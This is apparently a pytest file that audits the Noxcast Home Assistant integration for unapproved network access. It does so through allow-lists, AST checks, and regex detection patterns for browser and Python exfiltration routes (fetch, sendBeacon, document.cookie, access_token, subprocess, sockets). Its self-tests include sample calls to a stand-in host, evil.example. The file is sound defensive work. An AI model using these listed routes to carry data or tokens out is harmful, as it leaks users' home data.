"""What Noxcast can reach, as tests: a new way out of Home Assistant fails here until someone adds it on purpose.

This finds accidents and makes a new access visible in the diff of this file. It cannot stop code that hides on
purpose (an address put together from pieces, for example): that is what the review and watching the network are for.
"""
import ast
import json
import re
from pathlib import Path

import pytest

PKG = Path(__file__).parent.parent / "custom_components" / "noxcast"
MODULES = sorted(p.stem for p in PKG.glob("*.py"))
SCRIPTS = sorted(p.name for p in (PKG / "frontend").glob("*.js"))

# every address in the integration: the weather service, the project's own pages, and the XML namespace of SVG
HOSTS = {"api.open-meteo.com", "archive-api.open-meteo.com", "satellite-api.open-meteo.com",
         "previous-runs-api.open-meteo.com", "ensemble-api.open-meteo.com", "github.com", "www.w3.org"}

# packages any module may import; an unknown one fails, so a new library is a decision
PACKAGES = {"__future__", "asyncio", "bisect", "collections", "contextlib", "copy", "csv", "dataclasses", "datetime",
            "enum", "functools", "hashlib", "homeassistant", "io", "itertools", "json", "logging", "math", "pathlib",
            "probatio", "random", "re", "statistics", "threading", "time", "types", "typing", "urllib.parse",
            "voluptuous", "xml.sax.saxutils"}
# what reaches the network or serves pages, and the only modules that may import it
NETWORK = {"aiohttp": {"sources"}, "aiohttp.web": {"panel"},
           "homeassistant.helpers.aiohttp_client.async_get_clientsession": {"sources"}}
HA_NETWORK = re.compile(r"^(homeassistant\.helpers\.(aiohttp_client|httpx_client|network)|logging\.handlers)\b")
# the parts of Home Assistant Noxcast builds on: its own entities and pages, and the recorder's history; any other
# integration (notify, mqtt, rest_command, ...) could carry data out
COMPONENTS = {"binary_sensor", "http", "image", "lovelace", "panel_custom", "recorder", "repairs", "sensor", "weather",
              "websocket_api"}

CODE_CALLS = {"eval", "exec", "compile", "__import__", "open"}
# files are written through Home Assistant's Store only, and Noxcast calls no actions of other integrations
METHODS = {"async_call", "call", "open", "write_text", "write_bytes", "touch", "mkdir", "rename", "unlink",
           "rmdir", "symlink_to", "hardlink_to", "create_connection", "create_datagram_endpoint", "open_connection",
           "sock_connect", "sock_sendto", "create_subprocess_exec", "create_subprocess_shell", "subprocess_exec",
           "subprocess_shell"}

# requests, code from text and other ways out of the browser; the scripts ask Home Assistant through its connection
BROWSER = re.compile(r"\bfetch\s*\(|XMLHttpRequest|\bWebSocket\b|EventSource|sendBeacon|RTCPeerConnection|\beval\s*\("
                     r"|\bnew\s+Function\b|\bcallService\b|\bnew\s+Image\b|createElement\(\s*[\"'](?:script|iframe|img)"
                     r"|document\.cookie|hassTokens|access_token|@import|importScripts"
                     r"|\bcallApi\b|\b(?:call_service|execute_script|fire_event)\b|\bnew\s+(?:Shared)?Worker\b"
                     r"|<(?:script|iframe|img|object|embed|form)\b|\.src\s*=(?!=)|\bwindow\.open\b"
                     r"|\blocation(?:\.href)?\s*=(?!=)|\blocation\.(?:assign|replace)\b")
# Home Assistant adds its token to these requests: only for the integration's own address
WITH_TOKEN = re.compile(r"\bfetchWithAuth\b(?!\(`/api/noxcast/)")
# "//host/…" takes the page's own scheme
NO_SCHEME = re.compile(r"[\"'`(]//[\w-]+(?:\.[\w-]+)+")
OWN_IMPORT = re.compile(r"import\(new URL\((?:\"\./[\w-]+\.js\"|module) \+ new URL\(import\.meta\.url\)\.search, import\.meta\.url\)")


def imported(tree: ast.AST) -> set[str]:
    """Full names of everything imported from outside the integration, also inside functions."""
    names = set()
    for node in ast.walk(tree):
        if isinstance(node, ast.Import):
            names |= {a.name for a in node.names}
        elif isinstance(node, ast.ImportFrom) and not node.level:
            names |= {f"{node.module}.{a.name}" for a in node.names}
    return names


def unknown_component(full: str) -> bool:
    """Another integration of Home Assistant than those in COMPONENTS, or all of them at once."""
    parts = full.split(".")
    return parts[:2] == ["homeassistant", "components"] and (len(parts) < 3 or parts[2] not in COMPONENTS)


def python_problems(name: str, source: str) -> list[str]:
    tree, out = ast.parse(source), []
    for full in sorted(imported(tree)):
        if full in NETWORK or full.split(".")[0] == "aiohttp" or HA_NETWORK.match(full):
            if name not in NETWORK.get(full, ()):
                out.append(f"network access through {full}")
        elif unknown_component(full):
            out.append(f"other integration {full}")
        elif not any(full == p or full.startswith(f"{p}.") for p in PACKAGES):
            out.append(f"unknown package {full}")
    for node in ast.walk(tree):
        if isinstance(node, ast.Name) and node.id in CODE_CALLS:
            out.append(f"line {node.lineno}: {node.id}")
        elif isinstance(node, ast.Attribute) and node.attr in METHODS:
            out.append(f"line {node.lineno}: .{node.attr}")
        elif (isinstance(node, ast.Attribute) and node.attr == "components"       # hass.config.components are only names
              and "hass" in (getattr(node.value, "id", ""), getattr(node.value, "attr", ""))):
            out.append(f"line {node.lineno}: hass.components")
        elif isinstance(node, ast.ImportFrom) and node.level:      # a library taken from the module that may use it
            out += [f"line {node.lineno}: {a.name} from .{node.module}" for a in node.names
                    if a.name in {full.split(".")[-1] for full in NETWORK}]
    return out


def script_problems(source: str) -> list[str]:
    code = re.sub(r"^\s*//.*$", "", source, flags=re.M)       # without comment lines
    out = [m.group() for pattern in (BROWSER, WITH_TOKEN, NO_SCHEME) for m in pattern.finditer(code)]
    if len(re.findall(r"\bimport\s*\(", code)) != len(OWN_IMPORT.findall(code)):
        out.append("import() of something else than an own script")
    return out


def hosts(text: str) -> set[str]:
    return {h.lower() for h in re.findall(r"(?:https?|wss?)://([^\s/\"'`<>)?#]+)", text, flags=re.I)}


@pytest.mark.parametrize("name", MODULES)
def test_only_the_weather_source_reaches_the_network(name):
    assert python_problems(name, (PKG / f"{name}.py").read_text(encoding="utf-8")) == []


@pytest.mark.parametrize("name", SCRIPTS)
def test_the_scripts_only_talk_to_home_assistant(name):
    assert script_problems((PKG / "frontend" / name).read_text(encoding="utf-8")) == []


def test_no_unknown_address():
    found = {p.name: hosts(p.read_text(encoding="utf-8")) - HOSTS
             for p in PKG.rglob("*") if p.suffix in {".py", ".js", ".json", ".yaml"}}
    assert {name: h for name, h in found.items() if h} == {}


def test_every_file_is_of_a_checked_kind():
    # a new kind of file (a compiled library, for example) would pass the tests above unseen
    kinds = {p.suffix for p in PKG.rglob("*") if p.is_file() and "__pycache__" not in p.parts}
    assert kinds <= {".py", ".js", ".json", ".yaml", ".png"}
    assert {p.parent for p in PKG.rglob("*.py")} == {PKG}
    assert {p.parent for p in PKG.rglob("*.js")} == {PKG / "frontend"}


def test_nothing_is_installed_with_the_integration():
    assert json.loads((PKG / "manifest.json").read_text(encoding="utf-8"))["requirements"] == []


@pytest.mark.parametrize("source", [
    "import requests", "import socket", "from urllib import request", "import urllib.request", "import subprocess",
    "import aiohttp", "from homeassistant.helpers.aiohttp_client import async_get_clientsession",
    "from homeassistant.helpers import aiohttp_client", "from homeassistant.components import mqtt",
    "def f():\n    import httpx", "eval('1')", "run = exec", "open('x')",
    "async def f(hass):\n    await hass.services.async_call('notify', 'x')", "hass.services.call('notify', 'x')",
    "from homeassistant.components import notify", "import homeassistant.components.rest_command",
    "from homeassistant import components", "hass.components.mqtt", "self.hass.components.mqtt",
    "import logging.handlers",
    "from logging.handlers import HTTPHandler", "path.open('w')", "path.touch()", "loop.sock_connect(s, a)",
    "loop.subprocess_exec(p)", "from .sources import aiohttp", "from .sources import async_get_clientsession",
])
def test_the_check_finds_python(source):
    assert python_problems("model", source)


@pytest.mark.parametrize("source", [
    "fetch('/x')", "new WebSocket(u)", "navigator.sendBeacon(u)", "import(u)", "document.createElement('script')",
    "hass.callService('a', 'b')", "new Function('x')",
    "hass.connection.sendMessagePromise({ type: 'call_service' })", "hass.callApi('POST', 'x')", "`<img src=\"${u}\">`",
    "`<script src=\"${u}\">`", "img.src = u", "window.open(u)", "location.href = u", "window.location = u",
    "location.assign(u)", "new Worker(u)",
    "hass.fetchWithAuth('https://evil.example')", "link.href = '//evil.example/x'",
])
def test_the_check_finds_scripts(source):
    assert script_problems(source)


def test_the_check_finds_addresses():
    assert hosts("x = 'https://evil.example/a' + \"WSS://api.open-meteo.com.evil.example\"") - HOSTS == {
        "evil.example", "api.open-meteo.com.evil.example"}
